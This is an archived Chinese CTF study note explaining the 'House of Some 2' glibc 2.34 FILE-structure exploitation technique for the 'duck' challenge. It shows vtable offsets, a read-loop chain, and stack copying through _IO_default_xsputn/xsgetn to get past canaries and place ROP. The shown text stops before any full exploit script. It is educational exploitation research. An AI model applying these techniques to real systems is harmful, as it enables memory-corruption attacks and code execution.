---
title: PWN学习笔记vol.4 —— House of Some 2
author: Tover. L
blog_name: Tover's Blog
blog_url: https://tover.xyz/
source_url: https://tover.xyz/p/PWN-Note-4-House-of-Some-2
published_at: '2025-02-27'
archived_at: '2026-12-29'
category: 03-binary-reverse
tags:
- writeup
- PWN
summary: 这篇继续libc-2.34的_IO_FILE利用，讲一下在_IO_file_jumps不可写的时候应该怎么打，还是以上次的duck为例.
license: 版权归原作者所有
content_hash: sha256:27b9b5d8a4ac1e985cfb55dd9f2ea715461a0a2116e368aad0c083aec0a513d2
---

> **原文标题**：PWN学习笔记vol.4 —— House of Some 2
> **作者 / 博客**：Tover. L（[Tover's Blog](https://tover.xyz/)）
> **原文链接**：<https://tover.xyz/p/PWN-Note-4-House-of-Some-2>
> **发布日期**：2025-02-27 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

这篇继续`libc-2.34`的`_IO_FILE`利用，讲一下在`_IO_file_jumps`不可写的时候应该怎么打，还是以上次的`duck`为例

题目：<https://www.nssctf.cn/problem/2388>

调试的`libc`：<https://ftp.gnu.org/gnu/libc/glibc-2.34.tar.gz>

# 回顾与各种House

上次的[笔记vol.3](https://tover.xyz/p/PWN-Note-3-Tcache-in-Libc-2-34-and-IO-File/)说到，在`libc-2.34`（或者更高版本的`libc`）中已经不能用`free_hook`去做控制流劫持，新的利用方法是去打`_IO_FILE`

在[笔记vol.3](https://tover.xyz/p/PWN-Note-3-Tcache-in-Libc-2-34-and-IO-File/)的最后说到，因为题目`duck`的`_IO_file_jumps`是可写的，所以可以修改`_IO_file_jumps`的`__overflow`指针为想要调用的函数，然后调用`puts`函数触发`_IO_OVERFLOW`，最终劫持控制流

但正常情况下，`_IO_file_jumps`是一个`const`变量，即不可写的变量，所以只是因为出题人故意降低难度才能用这样的方法

而且因为`IO_validate_vtable`的检查存在，所以也不能去把`vtable`指向我伪造的`_IO_jump_t`结构体

那么该怎么打呢，网上搜以下可以找到各种奇奇怪怪的`House`，这里列举几个比较新/出名的

- [House of apple](https://bbs.kanxue.com/thread-273418.htm)
- [House of apple 2](https://bbs.kanxue.com/thread-273832.htm)
- [House of apple 3](https://bbs.kanxue.com/thread-273863.htm)
- [House of some](https://blog.csome.cc/p/house-of-some/)
- [House of some 2](https://blog.csome.cc/p/house-of-some-2/)

其中`House of apple 1~3`和`house of some 1`都是用的`exit`的链（他们介绍中是这样说的，至于能不能转到别的入口就有空再研究一下，留个坑），而`house of some 2`用的是`puts`的链

根据上次的分析，因为题目的程序不会退出，所以就不适合用`exit`的链，于是下面就讲一下怎么用`house of some 2`去打吧

# House of Some 2

先来讲讲理论部分，在 [@Csome 的博客](https://blog.csome.cc/p/house-of-some-2/)上面也有挺详细的介绍了，这里复述一下

## Part.1 一切的入口

先来看看`_IO_wfile_underflow_maybe_mmap`这个函数，在`libio/wfileops.c`中

```c
static wint_t
_IO_wfile_underflow_maybe_mmap (FILE *fp)
{
  /* This is the first read attempt.  Doing the underflow will choose mmap
     or vanilla operations and then punt to the chosen underflow routine.
     Then we can punt to ours.  */
  if (_IO_file_underflow_maybe_mmap (fp) == EOF)
    return WEOF;

  return _IO_WUNDERFLOW (fp);
}
```

调用了`_IO_file_underflow_maybe_mmap`和`_IO_WUNDERFLOW`

追进`_IO_file_underflow_maybe_mmap`，在`libio/fileops.c`中

```c
int
_IO_file_underflow_maybe_mmap (FILE *fp)
{
  /* This is the first read attempt.  Choose mmap or vanilla operations
     and then punt to the chosen underflow routine.  */
  decide_maybe_mmap (fp);
  return _IO_UNDERFLOW (fp);
}
```

调用了`decide_maybe_mmap`和`_IO_UNDERFLOW`

继续追进`decide_maybe_mmap`，在`libio/fileops.c`中

```c
static void
decide_maybe_mmap (FILE *fp)
{
  /* We use the file in read-only mode.  This could mean we can
     mmap the file and use it without any copying.  But not all
     file descriptors are for mmap-able objects and on 32-bit
     machines we don't want to map files which are too large since
     this would require too much virtual memory.  */
  struct __stat64_t64 st;

  if (_IO_SYSSTAT (fp, &st) == 0		// <=
      && S_ISREG (st.st_mode) && st.st_size != 0
      /* Limit the file size to 1MB for 32-bit machines.  */
      && (sizeof (ptrdiff_t) > 4 || st.st_size < 1*1024*1024)
      /* Sanity check.  */
      && (fp->_offset == _IO_pos_BAD || fp->_offset <= st.st_size))
    {
      /* Try to map the file.  */
      void *p;

      p = __mmap64 (NULL, st.st_size, PROT_READ, MAP_SHARED, fp->_fileno, 0);
      if (p != MAP_FAILED)
	{
	  /* OK, we managed to map the file.  Set the buffer up and use a
	     special jump table with simplified underflow functions which
	     never tries to read anything from the file.  */

	  if (__lseek64 (fp->_fileno, st.st_size, SEEK_SET) != st.st_size)
	    {
	      (void) __munmap (p, st.st_size);
	      fp->_offset = _IO_pos_BAD;
	    }
	  else
	    {
	      _IO_setb (fp, p, (char *) p + st.st_size, 0);

	      if (fp->_offset == _IO_pos_BAD)
		fp->_offset = 0;

	      _IO_setg (fp, p, p + fp->_offset, p + st.st_size);
	      fp->_offset = st.st_size;

	      if (fp->_mode <= 0)
		_IO_JUMPS_FILE_plus (fp) = &_IO_file_jumps_mmap;
	      else
		_IO_JUMPS_FILE_plus (fp) = &_IO_wfile_jumps_mmap;
	      fp->_wide_data->_wide_vtable = &_IO_wfile_jumps_mmap;

	      return;
	    }
	}
    }

  /* We couldn't use mmap, so revert to the vanilla file operations.  */

  if (fp->_mode <= 0)
    _IO_JUMPS_FILE_plus (fp) = &_IO_file_jumps;		// <=
  else
    _IO_JUMPS_FILE_plus (fp) = &_IO_wfile_jumps;
  fp->_wide_data->_wide_vtable = &_IO_wfile_jumps;	// <=
}
```

重点关注中间调用了`_IO_SYSSTAT (fp, &st)`，还有最后几步做了`vtable`和`_wide_vtable`的恢复，把`vtable`恢复为`_IO_file_jumps`，把`_wide_vtable`恢复为`_IO_wfile_jumps`

`_IO_SYSSTAT (fp, &st)`是一个很特别的调用，因为`st`是一个栈上的参数，所以`&st`相当于把一个栈上的地址作为入参传给`_IO_SYSSTAT`，这样就有机会通过`_IO_SYSSTAT`指向的函数泄露栈地址，或者控制栈

先来把以上这些串起来，会得到这样的几层调用

```c
_IO_wfile_underflow_maybe_mmap (FILE *fp)
> _IO_file_underflow_maybe_mmap (fp)
==> decide_maybe_mmap (fp)
====> _IO_SYSSTAT (fp, &st)
====> // revert vtable and _wide_vtable
==> _IO_UNDERFLOW (fp)
> _IO_WUNDERFLOW (fp)
```

这里从上帝视角来看一下，我假设`_IO_SYSSTAT (fp, &st)`一定可以打成功，那么就需要通过`puts`函数调用`_IO_wfile_underflow_maybe_mmap`

参考[笔记vol.3](https://tover.xyz/p/PWN-Note-3-Tcache-in-Libc-2-34-and-IO-File/#puts%E7%9A%84%E6%94%BB%E5%87%BB%E9%93%BE)，`puts`函数里面会通过`stdout`调用`_IO_file_jumps`的`_IO_sputn`

再来看看`_IO_wfile_underflow_maybe_mmap`所在的`_IO_jump_t`结构，是`libio/wfileops.c:1073`的`_IO_wfile_underflow_maybe_mmap`

```c
const struct _IO_jump_t _IO_wfile_jumps_maybe_mmap libio_vtable =
{
  JUMP_INIT_DUMMY,
  JUMP_INIT(finish, _IO_new_file_finish),
  JUMP_INIT(overflow, (_IO_overflow_t) _IO_wfile_overflow),
  JUMP_INIT(underflow, (_IO_underflow_t) _IO_wfile_underflow_maybe_mmap),	// <=
  JUMP_INIT(uflow, (_IO_underflow_t) _IO_wdefault_uflow),
  JUMP_INIT(pbackfail, (_IO_pbackfail_t) _IO_wdefault_pbackfail),
  JUMP_INIT(xsputn, _IO_wfile_xsputn),
  JUMP_INIT(xsgetn, _IO_file_xsgetn),
  JUMP_INIT(seekoff, _IO_wfile_seekoff),
  JUMP_INIT(seekpos, _IO_default_seekpos),
  JUMP_INIT(setbuf, _IO_file_setbuf_mmap),
  JUMP_INIT(sync, (_IO_sync_t) _IO_wfile_sync),
  JUMP_INIT(doallocate, _IO_wfile_doallocate),
  JUMP_INIT(read, _IO_file_read),
  JUMP_INIT(write, _IO_new_file_write),
  JUMP_INIT(seek, _IO_file_seek),
  JUMP_INIT(close, _IO_file_close),
  JUMP_INIT(stat, _IO_file_stat),
  JUMP_INIT(showmanyc, _IO_default_showmanyc),
  JUMP_INIT(imbue, _IO_default_imbue)
};
```

观察可得，上面的`underflow`和`xsputn`相差了`3`个指针，在`64`位的机器中，一个指针是`8`字节，也就是相差了`0x18`个字节

所以这里如果我要用`puts`去调用`_IO_wfile_underflow_maybe_mmap`的话，可以把`stdout`的`vtable`指向`&_IO_wfile_jumps_maybe_mmap - 0x18`，这样`stdout.vtable->__xsputn`就会指向`_IO_wfile_jumps_maybe_mmap->__underflow`，也就是`_IO_wfile_underflow_maybe_mmap`

```c
stdout.vtable = &_IO_wfile_jumps_maybe_mmap - 0x18
```

而且`&_IO_wfile_jumps_maybe_mmap - 0x18`是一个合法的地址，可以通过`IO_validate_vtable`的检查

## Part.2 利用_IO_SYSREAD实现循环调用

先看一下这样修改后会发生什么事

在把`stdout`的`vtable`改成`&_IO_wfile_jumps_maybe_mmap - 0x18`后，原来的`stat`也会跟着偏移，变成`write`，也就是会调用`_IO_new_file_write`，可以直接把这东西看成是`write`函数，`fd`是`stdout`的`_fileno`

```c
ssize_t
_IO_new_file_write (FILE *f, const void *data, ssize_t n)
{
  ssize_t to_do = n;
  while (to_do > 0)
    {
      ssize_t count = (__builtin_expect (f->_flags2
                                         & _IO_FLAGS2_NOTCANCEL, 0)
			   ? __write_nocancel (f->_fileno, data, to_do)
			   : __write (f->_fileno, data, to_do));
      if (count < 0)
	{
	  f->_flags |= _IO_ERR_SEEN;
	  break;
	}
      to_do -= count;
      data = (void *) ((char *) data + count);
    }
  n -= to_do;
  if (f->_offset >= 0)
    f->_offset += n;
  return n;
}
```

然后在`decide_maybe_mmap`的最后会恢复`vtable`和`_wide_vtable`，也就是说`_IO_UNDERFLOW`就是调用的是`_IO_file_jumps`的`_IO_file_underflow`，`_IO_WUNDERFLOW`调用的是`_IO_wfile_jumps`的`_IO_wfile_underflow`

那么理论上原来的几层调用就会变成

```c
_IO_puts (const char *str)
>_IO_wfile_underflow_maybe_mmap (stdout)
==> _IO_file_underflow_maybe_mmap (stdout)
====> decide_maybe_mmap (stdout)
======> write (stdout.file._fileno, &st, ??)    // _IO_SYSSTAT
======> // revert vtable and _wide_vtable
====> _IO_file_underflow (stdout)               // _IO_UNDERFLOW
==> _IO_wfile_underflow (stdout)                // _IO_WUNDERFLOW
```

这里因为原来的`_IO_SYSSTAT (fp, &st)`只有两个参数，所以`write`的第三个参数（也就是`write`的大小）大概率会不可控，但这里先不管这个

先来看看`_IO_file_underflow`干了什么，在`libio/fileops.c:460`

```c
int
_IO_new_file_underflow (FILE *fp)
{
  ssize_t count;

  /* C99 requires EOF to be "sticky".  */
  if (fp->_flags & _IO_EOF_SEEN)
    return EOF;

  if (fp->_flags & _IO_NO_READS)
    {
      fp->_flags |= _IO_ERR_SEEN;
      __set_errno (EBADF);
      return EOF;
    }
  if (fp->_IO_read_ptr < fp->_IO_read_end)
    return *(unsigned char *) fp->_IO_read_ptr;

  if (fp->_IO_buf_base == NULL)
    {
      /* Maybe we already have a push back pointer.  */
      if (fp->_IO_save_base != NULL)
	{
	  free (fp->_IO_save_base);
	  fp->_flags &= ~_IO_IN_BACKUP;
	}
      _IO_doallocbuf (fp);
    }

  /* FIXME This can/should be moved to genops ?? */
  if (fp->_flags & (_IO_LINE_BUF|_IO_UNBUFFERED))
    {
      /* We used to flush all line-buffered stream.  This really isn't
	 required by any standard.  My recollection is that
	 traditional Unix systems did this for stdout.  stderr better
	 not be line buffered.  So we do just that here
	 explicitly.  --drepper */
      _IO_acquire_lock (stdout);

      if ((stdout->_flags & (_IO_LINKED | _IO_NO_WRITES | _IO_LINE_BUF))
	  == (_IO_LINKED | _IO_LINE_BUF))
	_IO_OVERFLOW (stdout, EOF);

      _IO_release_lock (stdout);
    }

  _IO_switch_to_get_mode (fp);

  /* This is very tricky. We have to adjust those
     pointers before we call _IO_SYSREAD () since
     we may longjump () out while waiting for
     input. Those pointers may be screwed up. H.J. */
  fp->_IO_read_base = fp->_IO_read_ptr = fp->_IO_buf_base;
  fp->_IO_read_end = fp->_IO_buf_base;
  fp->_IO_write_base = fp->_IO_write_ptr = fp->_IO_write_end
    = fp->_IO_buf_base;

  count = _IO_SYSREAD (fp, fp->_IO_buf_base,			// <=
		       fp->_IO_buf_end - fp->_IO_buf_base);
  if (count <= 0)
    {
      if (count == 0)
	fp->_flags |= _IO_EOF_SEEN;
      else
	fp->_flags |= _IO_ERR_SEEN, count = 0;
  }
  fp->_IO_read_end += count;
  if (count == 0)
    {
      /* If a stream is read to EOF, the calling application may switch active
	 handles.  As a result, our offset cache would no longer be valid, so
	 unset it.  */
      fp->_offset = _IO_pos_BAD;
      return EOF;
    }
  if (fp->_offset != _IO_pos_BAD)
    _IO_pos_adjust (fp->_offset, count);
  return *(unsigned char *) fp->_IO_read_ptr;
}
libc_hidden_ver (_IO_new_file_underflow, _IO_file_underflow)
```

挺长的，重点关注中间调用了

```c
count = _IO_SYSREAD (fp, fp->_IO_buf_base, fp->_IO_buf_end - fp->_IO_buf_base);
```

也就是`_IO_file_jumps`的`_IO_file_read`

```c
ssize_t
_IO_file_read (FILE *fp, void *buf, ssize_t size)
{
  return (__builtin_expect (fp->_flags2 & _IO_FLAGS2_NOTCANCEL, 0)
	  ? __read_nocancel (fp->_fileno, buf, size)
	  : __read (fp->_fileno, buf, size));
}
libc_hidden_def (_IO_file_read)
```

大概可以理解为调用了`read`函数，`fd`是`stdout`的`_fileno`

```c
read(stdout.file._fileno, stdout.file._IO_buf_base, stdout.file._IO_buf_end - stdout.file._IO_buf_base)
```

因为前面的`uaf`可以控制`stdout.file`，所以这三个参数都能控制，所以就可以往任意地方写东西

```c
stdout.file._fileno      = 0
stdout.file._IO_buf_base = &buf
stdout.file._IO_buf_end  = &buf + n
```

就可以调用

```c
read(0, &buf, n)
```

问题是，写什么呢

**如果**在前面的`write (stdout.file._fileno, &st, ??)`中，第三个参数足够大的话，就有可能泄露栈地址，这样的话就可以往栈上写`rop`，实现栈溢出

但到这里`rdx`的概率其实挺小的，实际测试也不大，就是不能泄露栈的地址

继续观察，在后面还有一个`_IO_WUNDERFLOW (fp)`的调用，那么如果让`_IO_SYSREAD`再一次去写`stdout`，只要长度足够，就可以写三样东西：

1. `stdout.file`的各个参数，用来修改入参和绕过各种条件
2. `stdout.file`的`struct _IO_wide_data *_wide_data`，把这个指针指向伪造的`struct _IO_wide_data`结构，就可以改`_IO_WIDE_JUMPS`对应的`_wide_vtable`
3. `stdout`的`vtable`，这个先接着往下看

首先修改`stdout.file._wide_data->_wide_vtable`，就可以让`_IO_WUNDERFLOW`去调用任意函数，`struct _IO_wide_data`的定义在`libio/libio.h`中

```c
/* Extra data for wide character streams.  */
struct _IO_wide_data
{
  wchar_t *_IO_read_ptr;	/* Current read pointer */
  wchar_t *_IO_read_end;	/* End of get area. */
  wchar_t *_IO_read_base;	/* Start of putback+get area. */
  wchar_t *_IO_write_base;	/* Start of put area. */
  wchar_t *_IO_write_ptr;	/* Current put pointer. */
  wchar_t *_IO_write_end;	/* End of put area. */
  wchar_t *_IO_buf_base;	/* Start of reserve area. */
  wchar_t *_IO_buf_end;		/* End of reserve area. */
  /* The following fields are used to support backing up and undo. */
  wchar_t *_IO_save_base;	/* Pointer to start of non-current get area. */
  wchar_t *_IO_backup_base;	/* Pointer to first valid character of
				   backup area */
  wchar_t *_IO_save_end;	/* Pointer to end of non-current get area. */

  __mbstate_t _IO_state;
  __mbstate_t _IO_last_state;
  struct _IO_codecvt _codecvt;

  wchar_t _shortbuf[1];

  const struct _IO_jump_t *_wide_vtable;	// <=
};

#define _IO_WIDE_JUMPS(THIS) \
  _IO_CAST_FIELD_ACCESS ((THIS), struct _IO_FILE, _wide_data)->_wide_vtable

#define _IO_WIDE_JUMPS_FUNC(THIS) _IO_WIDE_JUMPS(THIS)

#define WJUMP0(FUNC, THIS) (_IO_WIDE_JUMPS_FUNC(THIS)->FUNC) (THIS)
#define WJUMP1(FUNC, THIS, X1) (_IO_WIDE_JUMPS_FUNC(THIS)->FUNC) (THIS, X1)
#define WJUMP2(FUNC, THIS, X1, X2) (_IO_WIDE_JUMPS_FUNC(THIS)->FUNC) (THIS, X1, X2)
#define WJUMP3(FUNC, THIS, X1,X2,X3) (_IO_WIDE_JUMPS_FUNC(THIS)->FUNC) (THIS, X1,X2, X3)
```

PS：有一点小细节是，`_IO_WIDE_JUMPS_FUNC`并不像`_IO_JUMPS_FUNC`那样有`IO_validate_vtable`的检查，所以其实可以把`_wide_vtable`指向我自己伪造的`_IO_jump_t`结构，但 @CSOME 的意思是，未来这个检查可能会被修复，所以下面就假设`_IO_WIDE_JUMPS_FUNC`也会有检查来打

到这里我还是想去打`_IO_SYSSTAT (fp, &st)`，而要继续触发这个的话，就只能把`_IO_WUNDERFLOW`指回`_IO_wfile_underflow_maybe_mmap`，也就相当于设置

```c
stdout.file._wide_data->_wide_vtable = &_IO_wfile_jumps_maybe_mmap
```

那么调用就会变成

```c
_IO_puts (const char *str)
>_IO_wfile_underflow_maybe_mmap (stdout)        // loop
==> _IO_file_underflow_maybe_mmap (stdout)
====> decide_maybe_mmap (stdout)
======> write (stdout.file._fileno, &st, ??)    // _IO_SYSSTAT
======> // revert vtable and _wide_vtable
====> _IO_file_underflow (stdout)               // _IO_UNDERFLOW
======> read(0, &_IO_2_1_stdout_, n)            // modify _wide_vtable
==> _IO_wfile_underflow_maybe_mmap (stdout)     // _IO_WUNDERFLOW
```

相当于实现了一个循环调用

## Part.3 利用_IO_SYSSTAT调用任意vtable函数

再来看看修改`vtable`可以怎么利用

在上面形成循环后，就可以嵌套

```c
// entrance
_IO_puts (const char *str)
> _IO_wfile_underflow_maybe_mmap (stdout)       // loop
==> _IO_file_underflow_maybe_mmap (stdout)
====> decide_maybe_mmap (stdout)
======> write (stdout.file._fileno, &st, ??)    // _IO_SYSSTAT
======> // revert vtable and _wide_vtable
====> _IO_file_underflow (stdout)               // _IO_UNDERFLOW
======> read(0, &_IO_2_1_stdout_, n0)           // modify _wide_vtable
==> _IO_wfile_underflow_maybe_mmap (stdout)     // _IO_WUNDERFLOW
// first loop
====> _IO_file_underflow_maybe_mmap (stdout)
======> decide_maybe_mmap (stdout)
========> _IO_SYSSTAT (stdout, &st, ??)         // arbitrary _IO_jump_t function
========> // revert vtable and _wide_vtable
======> _IO_file_underflow (stdout)             // _IO_UNDERFLOW
========> read(0, &_IO_2_1_stdout_, n1)         // modify _wide_vtable
====> _IO_wfile_underflow_maybe_mmap (stdout)   // _IO_WUNDERFLOW
```

也就是通过修改`vtable`，可以让其中的`_IO_SYSSTAT`调用任意`_IO_jump_t`结构的函数

这里先**举个栗子**，假设我想通过`read`去覆盖`&st`之后栈上的返回地址，那么我就可以让`_IO_SYSSTAT`指向`_IO_file_read`，也就是

```c
stdout.vtable = &_IO_file_jumps - 0x20
```

那么上面的`_IO_SYSSTAT (stdout, &st, ??)`就是调用

```c
_IO_file_read(stdout, &st, ??)
```

在里面也就会调用

```c
read(stdout.file._fileno, &st, ??)
```

到这里有个比较麻烦的事是，`read`函数有三个参数，而正常的`_IO_SYSSTAT`只有两个参数，所以这里的第三个参数，也就是写的字节长度并不能控制

于是 @CSOME 就做了个**假设**，还记得在入口的时候做了一次

```c
read(0, &_IO_2_1_stdout_, n)
```

这里的第三个参数是可以控制的

```c
n = stdout.file._IO_buf_end - stdout.file._IO_buf_base
```

那么**假设**在这次`read`到我第一次循环中调用`_IO_SYSSTAT`的时候，寄存器`rdx`都没有被动过的话，呢么到我调用`_IO_SYSSTAT`的时候，`rdx`都还是这个`n`，也就可以控制第三个参数，相当于调用了

```c
_IO_SYSSTAT (stdout, &st, n)
```

这是一个挺强的假设，因为`rdx`是一个挺常用的寄存器，但按照 @CSOME 的说法，高版本的`libc`为了提高`rop`的难度，会减少`rdx`寄存器的使用

![](./images/01.webp)

额，暂时就信他一下吧，反正我用题目的给的`libc`是打不通的

自己编译的`libc`的话，优化至少要开到`O3`以上才能打（看偏移估计题目给的是`O2`），`O2`以下都会有一个绕不过的地方把`rdx`改成不可利用的值，这个后面讲题目的时候再说

## Part.4 绕过Canary

即使假设`rdx`可以被控制，这里也还有一个问题，就是覆盖`&st`之后栈上的返回地址时，并不知道`canary`

而且这里也不能通过`write`之类的函数去泄露`canary`，因为在这个循环中需要设置

```c
stdout.file._fileno = 0
```

这样才能保证能够进入下一次循环，也就是在泄露`canary`后再去用`read`覆盖栈

而调用`write`输出的话需要`_fileno = 1`

PS：我自己编译的`libc`上好像并没有`canary`的这个东西，原理未明，不知道是不是跟编译参数有关，如果题目给的`libc`也没有的话，这里就可以直接用`read`去打，下面讲的时有`canary`的情况

于是鬼才 @Csome 就搞了个用`_IO_default_xsputn`和`_IO_default_xsgetn`移栈的方法

### _IO_default_xsputn

先来看看`_IO_default_xsputn`函数，在`libio/strops.c`的`_IO_str_jumps`和`libio/opvsprintf.c`的`_IO_str_chk_jumps`中被用到，定义在`libio/genops.c`中

```c
size_t
_IO_default_xsputn (FILE *f, const void *data, size_t n)
{
  const char *s = (char *) data;
  size_t more = n;
  if (more <= 0)
    return 0;
  for (;;)
    {
      /* Space available. */
      if (f->_IO_write_ptr < f->_IO_write_end)
	{
	  size_t count = f->_IO_write_end - f->_IO_write_ptr;
	  if (count > more)
	    count = more;
	  if (count > 20)
	    {
	      f->_IO_write_ptr = __mempcpy (f->_IO_write_ptr, s, count);	// <=
	      s += count;
	    }
	  else if (count)
	    {
	      char *p = f->_IO_write_ptr;
	      ssize_t i;
	      for (i = count; --i >= 0; )
		*p++ = *s++;
	      f->_IO_write_ptr = p;
	    }
	  more -= count;
	}
      if (more == 0 || _IO_OVERFLOW (f, (unsigned char) *s++) == EOF)
	break;
      more--;
    }
  return n - more;
}
libc_hidden_def (_IO_default_xsputn)
```

主要关注其中的

```c
__mempcpy (f->_IO_write_ptr, s, count)
```

如果能到这里也就能实现

```c
mempcpy(stdout.file._IO_write_ptr, &st, stdout.file._IO_write_end - stdout.file._IO_write_ptr)
```

也就是可以把`&st`的`stdout.file._IO_write_end- stdout.file._IO_write_ptr`个字节复制到`stdout.file._IO_write_ptr`指向的地方

于是就可以实现把栈复制到一个我指定的地方

接着往下看，有一个

```c
if (more == 0 || _IO_OVERFLOW (f, (unsigned char) *s++) == EOF)
```

这里因为`stdout`的`vtable`已经被改过，所以`_IO_OVERFLOW`其实并不是`_IO_file_overflow`，就有可能会崩

先看能不能让`more == 0`为真，把后面的截断

看一下这里`more = rdx`、`more - count == 0`，其实就是要

```c
count = stdout.file._IO_write_end - stdout.file._IO_write_ptr == rdx
```

`rdx`即`_IO_default_xsputn`的第三个参数，如果通过让`_IO_SYSSTAT`指向`_IO_default_xsputn`的方式来调用的话，那么根据上面的假设，就是上一次的`stdout.file._IO_buf_end - stdout.file._IO_buf_base`

也就是这次调用`_IO_SYSSTAT`的`stdout.file._IO_write_end - stdout.file._IO_write_ptr`等于上一次调用`_IO_SYSSTAT`的`stdout.file._IO_buf_end - stdout.file._IO_buf_base`就可以绕过这里的`if`条件

### _IO_default_xsgetn

`_IO_default_xsgetn`差不多是`_IO_default_xsputn`的逆操作，先看源码，也在`libio/genops.c`中

```c
size_t
_IO_default_xsgetn (FILE *fp, void *data, size_t n)
{
  size_t more = n;
  char *s = (char*) data;
  for (;;)
    {
      /* Data available. */
      if (fp->_IO_read_ptr < fp->_IO_read_end)
	{
	  size_t count = fp->_IO_read_end - fp->_IO_read_ptr;
	  if (count > more)
	    count = more;
	  if (count > 20)
	    {
	      s = __mempcpy (s, fp->_IO_read_ptr, count);	// <=
	      fp->_IO_read_ptr += count;
	    }
	  else if (count)
	    {
	      char *p = fp->_IO_read_ptr;
	      int i = (int) count;
	      while (--i >= 0)
		*s++ = *p++;
	      fp->_IO_read_ptr = p;
	    }
	    more -= count;
	}
      if (more == 0 || __underflow (fp) == EOF)
	break;
    }
  return n - more;
}
libc_hidden_def (_IO_default_xsgetn)
```

重点关注其中的

```c
__mempcpy (s, fp->_IO_read_ptr, count)
```

到这里就相当于实现了

```c
mempcpy(&st, stdout.file._IO_read_ptr, stdout.file._IO_read_end - stdout.file._IO_read_ptr)
```

也就是可以把`stdout.file._IO_read_ptr`指向的`stdout.file._IO_read_end - stdout.file._IO_read_ptr`个字节复制回`&st`

于是就可以把一段我指定的内容复制回栈上

同样这里也有一个`__underflow`的调用可能需要绕过

```c
if (more == 0 || __underflow (fp) == EOF)
```

也就可能需要

```c
count = stdout.file._IO_read_end - stdout.file._IO_read_ptr = rdx
```

即这次调用`_IO_SYSSTAT`的`stdout.file._IO_read_end - stdout.file._IO_read_ptr`等于上一次调用`_IO_SYSSTAT`的`stdout.file._IO_buf_end - stdout.file._IO_buf_base`

PS：这一步其实有一点不太完美的地方是要设置`_IO_read_ptr`和`_IO_read_end`，而在`_IO_file_underflow`的`_IO_SYSREAD`之前有一个这样的检查

```c
if (fp->_IO_read_ptr < fp->_IO_read_end)
  return *(unsigned char *) fp->_IO_read_ptr;
```

也就是如果要执行`_IO_default_xsgetn`的话这个检查是绕不过去的，即不能在后面继续做循环

不过既然`rop`都写上去了，结束循环也没啥问题

### 如何写栈

把`_IO_default_xsputn`和`_IO_default_xsgetn`结合起来，就可以实现

1. 通过`_IO_default_xsputn`把`&st`后面的内容复制到一个我可控的地方
2. 在复制的栈上绕过`canary`写返回地址，或者泄露`canary`
3. 通过`_IO_default_xsgetn`把修改后的栈复制回`&st`

那么调用就变成了两次循环，然后到`rop`

```c
// entrance
_IO_puts (const char *str)
> _IO_wfile_underflow_maybe_mmap (stdout)           // loop
==> _IO_file_underflow_maybe_mmap (stdout)
====> decide_maybe_mmap (stdout)
======> write (stdout.file._fileno, &st, ??)        // _IO_SYSSTAT
======> // revert vtable and _wide_vtable
====> _IO_file_underflow (stdout)                   // _IO_UNDERFLOW
======> read(0, &_IO_2_1_stdout_, n0)               // modify _wide_vtable
==> _IO_wfile_underflow_maybe_mmap (stdout)         // _IO_WUNDERFLOW
// first loop
====> _IO_file_underflow_maybe_mmap (stdout)
======> decide_maybe_mmap (stdout)
========> _IO_default_xsputn (stdout, &st, rdx)
==========> __mempcpy (_IO_write_ptr, &st, count)   // copy &st to _IO_write_ptr
========> // revert vtable and _wide_vtable
======> _IO_file_underflow (stdout)                 // _IO_UNDERFLOW
========> read(0, &_IO_2_1_stdout_, n1)             // modify _wide_vtable
====> _IO_wfile_underflow_maybe_mmap (stdout)       // _IO_WUNDERFLOW
// second loop
======> _IO_file_underflow_maybe_mmap (stdout)
========> decide_maybe_mmap (stdout)
==========> _IO_default_xsgetn (stdout, &st, rdx)
============> __mempcpy (&sts, _IO_read_ptr, count) // copy &st to _IO_write_ptr
==========> // revert vtable and _wide_vtable
========> _IO_file_underflow (stdout)               // _IO_UNDERFLOW
==========> // pass _IO_SYSREAD
========> // return to rop
======> rop
```

# duck（O3）

理论是理论，实际打的话有些细节还是会不一样的

看回`duck`这题，有几点和 @CSOME 说的条件不一样

1. 这题的库是`libc-2.34`，而不是`libc-2.35`以上
2. 这题的库是出题人自己编译的，而不是`Ubuntu GLIBC 2.**`

直接说结论的话，就是直接用题目的`libc`打不了，如果自己用`O3`以上优化编译一个`libc`的话就可以打，但跟纯血的`House of Some 2`会有差别

下面就说一下我在`libc-2.34-O3`上打的时候会有什么差别，顺便说一下`House of Some 2`的一些细节

首先给一个我编好的库：<libc-2.34-debug-O3.zip>

或者也可以自己编译，编译方法可以参考[这里](https://tover.xyz/p/libc-compile/)，编译命令（注意`/path/to/glibc-2.34/x64`改成你自己的`glibc-2.34/x64`位置）

```c
mkdir build x64
cd build
CC="gcc" CXX="g++" \
    CFLAGS="-g -g3 -ggdb -gdwarf-4 -O3 -Wno-error" \
    CXXFLAGS="-g -g3 -ggdb -gdwarf-4 -O3 -Wno-error" \
    ../configure --prefix=/path/to/glibc-2.34/x64 --disable-werror
make -j8
make install
```

## Part.1 入口

在[笔记vol.3](https://tover.xyz/p/PWN-Note-3-Tcache-in-Libc-2-34-and-IO-File)中，已经实现了`heap_base`和`libc_base`的泄露，同时也可以往任意地址写`0x100`个字节

那么按`House of Some 2`的做法，之后应该要去写`_IO_2_1_stdout_`，而 `_IO_2_1_stdout_`的大小是`0xe0`，所以刚好够写

接下来看看具体需要写什么

首先，我们需要让`puts`函数进入`_IO_wfile_underflow_maybe_mmap`，那么就是让`_IO_XSPUTN` 指向`_IO_wfile_underflow_maybe_mmap`，即让`_IO_2_1_stdout_`的`vtable`指向`&_IO_wfile_jumps_maybe_mmap - 0x18`

然后进到`decide_maybe_mmap`中，需要让以下`if`条件为假

```c
if (_IO_SYSSTAT (fp, &st) == 0
    && S_ISREG (st.st_mode) && st.st_size != 0
    /* Limit the file size to 1MB for 32-bit machines.  */
    && (sizeof (ptrdiff_t) > 4 || st.st_size < 1*1024*1024)
    /* Sanity check.  */
    && (fp->_offset == _IO_pos_BAD || fp->_offset <= st.st_size))
```

这让才能避免程序在`if`中被`return`，不然会跳过`vtable`和`_wide_vtable`的恢复

我自己测试，在`_IO_SYSSTAT`被改掉的情况下这个`if`是大概率不满足的，如果实在不行的话可以去设置`(fp->_offset == _IO_pos_BAD || fp->_offset <= st.st_size)`为假

接着在恢复`vtable`和`_wide_vtable`时，需要让`vtable`指向`_IO_file_jumps`，所以需要设置`_mode <= 0`

```c
if (fp->_mode <= 0)
  _IO_JUMPS_FILE_plus (fp) = &_IO_file_jumps;
else
